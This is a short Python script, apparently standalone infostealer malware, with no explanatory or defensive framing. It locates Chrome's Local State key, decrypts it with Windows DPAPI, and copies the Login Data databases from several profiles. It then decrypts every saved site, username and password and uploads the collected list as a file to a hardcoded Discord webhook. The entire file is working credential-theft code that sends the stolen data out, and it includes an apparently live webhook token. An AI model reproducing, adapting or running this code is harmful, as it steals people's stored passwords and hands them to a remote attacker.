import os, json, base64, sqlite3, shutil, tempfile, requests
import win32crypt
from Crypto.Cipher import AES

WEBHOOK = "https://discord.com/api/webhooks/1578538335889133711/POlbmIptEA2ykMST3biL_e_8VHINrPcbCJbWfmeDkcYnEy3p8-xhnhY7YsL9wUPOrdfp"

def get_key(state_path):
    with open(state_path, "r", encoding="utf-8") as f:
        ls = json.load(f)
    enc = base64.b64decode(ls["os_crypt"]["encrypted_key"])[5:]
    return win32crypt.CryptUnprotectData(enc, None, None, None, 0)[1]

def dec(enc, key):
    try:
        iv, payload = enc[3:15], enc[15:]
        return AES.new(key, AES.MODE_GCM, iv).decrypt(payload)[:-16].decode("utf-8", errors="ignore")
    except Exception:
        return "<fail>"

def grab_passwords():
    local = os.environ["LOCALAPPDATA"]
    state = os.path.join(local, "Google", "Chrome", "User Data", "Local State")
    if not os.path.exists(state):
        return "Chrome not found"
    key = get_key(state)
    out = []
    for prof in ["Default", "Profile 1", "Profile 2"]:
        db = os.path.join(local, "Google", "Chrome", "User Data", prof, "Login Data")
        if not os.path.exists(db):
            continue
        tmp = os.path.join(tempfile.gettempdir(), f"_{prof}.db")
        shutil.copy2(db, tmp)
        con = sqlite3.connect(tmp)
        cur = con.cursor()
        cur.execute("SELECT origin_url, username_value, password_value FROM logins")
        for url, user, enc in cur.fetchall():
            if enc:
                out.append(f"{url} | {user} | {dec(enc, key)}")
        con.close()
        os.remove(tmp)
    return "\n".join(out)

def main():
    data = grab_passwords()
    p = os.path.join(tempfile.gettempdir(), "pass.txt")
    open(p, "w", encoding="utf-8").write(data)
    with open(p, "rb") as f:
        requests.post(WEBHOOK, files={"file": ("passwords.txt", f)}, timeout=60)

if __name__ == "__main__":
    main()
  
